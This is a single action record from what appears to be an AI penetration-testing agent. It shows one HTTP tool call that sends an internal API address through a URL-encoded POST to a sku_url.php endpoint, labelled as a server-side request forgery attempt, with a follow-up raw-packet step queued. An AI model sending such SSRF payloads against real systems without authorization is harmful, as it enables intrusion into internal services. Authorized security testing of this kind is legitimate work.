# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用标准POST+URL编码传递内部API地址，避免multipart解析问题

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察内部API对url编码参数的响应差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:8081/sku_url.php\", \"method\": \"POST\", \"post-params\": \"url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process\", \"content-type\": \"application/x-www-form-urlencoded\", \"timeout\": 15, \"show-request\": \"yes\"}","human_readable_thought":"改用标准POST+URL编码传递内部API地址，避免multipart解析问题","identifier":"ssrf_url_encoded_upload","next_movements":[{"id":"ssrf_raw_packet_upload","op":"doing"}]}
```

